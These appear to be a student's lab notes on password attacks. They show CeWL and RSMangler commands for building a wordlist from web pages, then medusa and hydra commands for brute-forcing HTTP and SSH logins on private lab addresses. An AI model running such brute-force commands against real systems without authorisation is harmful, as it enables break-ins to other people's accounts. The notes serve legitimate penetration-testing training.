### Notes on using CEWL

I used the following command to parse through the html pages:

`cewl -m 7 192.168.4.243/bios/[Ln].html > [fn]cewl.txt`

the `-m` is for the minimum character length of the words it's looking for.

### Notes on using RSMANGLER with parameters

I used this for mangling the cewl.txt files:

`rsmangler -m 9 -x 12 -f [fn]cewl.txt -o [fn]rs.txt`

The `-m` is for specifying minimum length and `-x` for maximum length. `-f` is for the input file. `-o` is for the output file.

### Notes on medusa, hydra, ncrack - whatever you used

I used medusa and hydra. For medusa, I used:

`medusa -h 192.168.4.246 -u [username] -P [fn]rs.txt -M http`

The `-h` is for host, of course. The `-u` is for a single username and do `-U` for a username file. The `-P` is for the password file, but do `-p` if it's just one password. The `-M` is for the service (ssh,http,etc).

For Hydra:

`hydra -l [username] -P [fn]rs.txt ssh://192.168.4.246`

The `-l` is for the username, the `-P` for the password file. Same type of deal as Medusa. The only difference is that you list the service as shown in the command. With `[service]://[host]`

Both Hydra and Medusa will stop their run through if they come across a successful password.

Important to document notes on output, errors etc.
You will need to do this in an assessment - make sure you have useful notes!